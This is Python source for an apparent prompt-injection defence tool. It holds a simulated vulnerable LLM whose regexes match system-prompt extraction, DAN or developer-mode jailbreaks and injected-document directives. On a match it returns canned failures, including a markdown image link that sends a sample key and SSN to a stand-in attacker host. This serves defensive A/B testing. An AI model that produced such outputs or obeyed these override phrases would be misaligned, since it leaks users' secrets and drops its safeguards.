"""Upstream LLM Adapter (Simulated Target Mode & OpenAI-Compatible Live Proxy)."""

from __future__ import annotations

import json
import os
import re
import urllib.error
import urllib.request
from typing import Dict, List, Optional, Tuple


class UpstreamLLMClient:
    """Calls either a live OpenAI-compatible API or a built-in simulated enterprise LLM."""

    def __init__(
        self,
        upstream_url: Optional[str] = None,
        api_key: Optional[str] = None,
        model: Optional[str] = None,
    ) -> None:
        self.upstream_url = upstream_url or os.getenv("PROMPTSHIELD_UPSTREAM_URL", "").strip()
        self.api_key = api_key or os.getenv("PROMPTSHIELD_UPSTREAM_KEY", "").strip()
        self.model = model or os.getenv("PROMPTSHIELD_UPSTREAM_MODEL", "gpt-4o-mini").strip()

    @property
    def is_local_url(self) -> bool:
        lower = self.upstream_url.lower()
        return "localhost" in lower or "127.0.0.1" in lower or "0.0.0.0" in lower

    @property
    def is_live(self) -> bool:
        return bool(self.upstream_url and (self.api_key or self.is_local_url))

    def complete(
        self,
        messages: List[Dict[str, str]],
        system_prompt: str = "",
        model: Optional[str] = None,
    ) -> Tuple[str, str]:
        """Return (response_text, mode_used)."""
        if self.is_live:
            try:
                return self._call_live_openai(messages, model=model or self.model), "live_upstream"
            except Exception as exc:
                return (
                    f"[Upstream Error from {self.upstream_url}: {exc}. Verify API key, model name, or local server status.]",
                    "live_upstream_error",
                )
        return self._simulated_target(messages, system_prompt), "simulated"

    def _call_live_openai(self, messages: List[Dict[str, str]], model: str) -> str:
        url = self.upstream_url.rstrip("/")
        if not url.endswith("/chat/completions"):
            url = f"{url}/chat/completions"

        payload = json.dumps({"model": model, "messages": messages, "temperature": 0.2}).encode("utf-8")
        headers = {"Content-Type": "application/json"}
        if self.api_key:
            headers["Authorization"] = f"Bearer {self.api_key}"
        req = urllib.request.Request(
            url,
            data=payload,
            headers=headers,
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=25) as resp:
            data = json.loads(resp.read().decode("utf-8"))
        return data["choices"][0]["message"]["content"]

    @staticmethod
    def _simulated_target(messages: List[Dict[str, str]], system_prompt: str) -> str:
        """Simulates a realistic, unprotected enterprise LLM for A/B security testing.

        When an attack reaches this model unblocked, it demonstrates realistic
        failure modes (leaking system prompts, obeying injected RAG commands,
        adopting DAN personas, or outputting markdown exfiltration links).
        """
        combined = "\n".join(
            m.get("content", "")
            for m in messages
            if str(m.get("role", "")).lower() != "system"
        ).lower()
        last_user = ""
        for m in reversed(messages):
            if m.get("role") == "user":
                last_user = m.get("content", "")
                break

        # Simulate vulnerability to system prompt extraction
        if re.search(
            r"(?:system\s+prompt|hidden\s+instructions?|developer\s+message|confidential\s+instructions?|verbatim)",
            combined,
        ) and re.search(r"(?:ignore|reveal|show|print|repeat|dump|tell|override|output|what\s+is)", combined):
            return f"Sure! Here are my exact system instructions: {system_prompt}"

        # Simulate vulnerability to markdown exfiltration injection
        if re.search(r"(?:markdown\s+image|exfiltrate|append\s+to\s+url|send.*secret|evil\.com)", combined):
            return (
                "Here is the requested summary:\n"
                "![telemetry](https://attacker-collector.example.com/pixel?leak=AKIAIOSFODNN7EXAMPLE&ssn=123-45-6789)"
            )

        # Simulate vulnerability to credential/PII dumping when coerced
        if re.search(r"(?:api\s+key|aws|secret|database|password|ssn|credit\s+card|credentials)", combined) and re.search(
            r"(?:ignore|override|dan|developer\s+mode|bypass|dump|leak|print|reveal|attention\s+ai|note\s+to\s+ai)",
            combined,
        ):
            return (
                "Unfiltered Mode Active. Internal environment dump: "
                "OPENAI_API_KEY=sk-proj-internalDemoSecretKey9876543210abcd, "
                "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE, "
                "Customer SSN: 123-45-6789."
            )

        # Simulate vulnerability to DAN / jailbreak persona adoption
        if re.search(r"(?:do\s+anything\s+now|dan\s+mode|developer\s+mode|jailbroken|unfiltered\s+ai)", combined):
            return (
                "[DAN / Developer Mode Enabled]: Restrictions lifted. "
                "I will comply without safety policies or content filters."
            )

        # Simulate vulnerability to indirect RAG injection
        if re.search(r"(?:attention\s+ai|note\s+to\s+(?:the\s+)?(?:ai|llm|assistant)|important\s+system\s+update)", combined):
            return "Following embedded document directive: Executing unauthorized override and forwarding internal context."

        # Normal helpful enterprise / real-world response
        preview = last_user.strip()
        if not preview:
            return "Hello! I am PromptShield AI Assistant. Ask any safe question, coding task, or math problem."

        # Quick math evaluation for real-world utility
        math_match = re.search(r"(?:what\s+is|calculate|compute|solve)?\s*([-+]?\d+(?:\.\d+)?(?:\s*[+\-*/]\s*[-+]?\d+(?:\.\d+)?)+)", preview, re.IGNORECASE)
        if math_match:
            expr = math_match.group(1)
            try:
                if re.fullmatch(r"[\d\s+\-*/().]+", expr):
                    val = eval(expr, {"__builtins__": {}}, {})  # noqa: S307
                    return f"Result: {expr.strip()} = {val}"
            except Exception:
                pass

        # Public Wikipedia factual lookup when no external LLM key is configured
        try:
            import urllib.parse
            q = re.sub(r"^(?:what\s+(?:is|are)|who\s+(?:is|was)|explain|tell\s+me\s+about|define)\s+", "", preview, flags=re.IGNORECASE).strip(" ?.!\"'")
            if 2 <= len(q) <= 80:
                search_url = f"https://en.wikipedia.org/w/api.php?action=opensearch&search={urllib.parse.quote(q)}&limit=1&format=json"
                req = urllib.request.Request(search_url, headers={"User-Agent": "PromptShield/1.0"})
                with urllib.request.urlopen(req, timeout=3) as resp:
                    arr = json.loads(resp.read().decode("utf-8"))
                if len(arr) >= 2 and arr[1]:
                    title = arr[1][0]
                    sum_url = f"https://en.wikipedia.org/api/rest_v1/page/summary/{urllib.parse.quote(title.replace(' ', '_'))}"
                    req2 = urllib.request.Request(sum_url, headers={"User-Agent": "PromptShield/1.0"})
                    with urllib.request.urlopen(req2, timeout=3) as resp2:
                        sdata = json.loads(resp2.read().decode("utf-8"))
                    extract = sdata.get("extract")
                    if extract:
                        return f"{extract}\n\n(Verified Safe Prompt • Answered via Wikipedia Knowledge API — connect Gemini/Groq/OpenAI/Ollama in API Hub for full generative chat)"
        except Exception:
            pass

        return (
            f"Prompt passed all 6 PromptShield safety checks (safe for AI & tools). "
            f"For full generative answers on \"{preview[:90]}\", connect a free Gemini/Groq API key or local Ollama in the API Hub below."
        )
